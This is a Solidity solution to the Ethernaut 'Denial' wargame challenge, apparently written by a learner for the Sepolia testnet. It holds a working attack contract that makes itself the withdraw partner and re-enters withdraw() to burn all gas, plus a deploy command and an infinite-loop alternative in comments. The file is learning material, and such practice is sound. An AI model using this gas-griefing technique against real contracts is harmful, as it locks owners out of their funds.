// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

/* Marcos Broc
* Zaragoza, Spain - 10/12/2026
* Refreshing my knowledge of Solidity and smart contracts
* by solving all of the Ethernaut challenges.
*/

/*
* > forge create DenialHack --rpc-url ${SEPOLIA_RPC_URL} --account updraft --broadcast --constructor-args ${DENIAL_INSTANCE_ADDRESS}
*/
interface IDenial {
    function withdraw() external;
    function setWithdrawPartner(address) external;
}

contract DenialHack {
    IDenial denialInstance;

    constructor(address denialInstanceAddress) {
        denialInstance = IDenial(denialInstanceAddress);
        denialInstance.setWithdrawPartner(address(this));
    }

    /**
     * Option 1: infinite loop to run out of gas
     * while (true) {}
     * Option 2: recursive call to eventually run out of gas
     * denialInstance.withdraw();
     */
    receive() external payable {
        denialInstance.withdraw();
    }
}

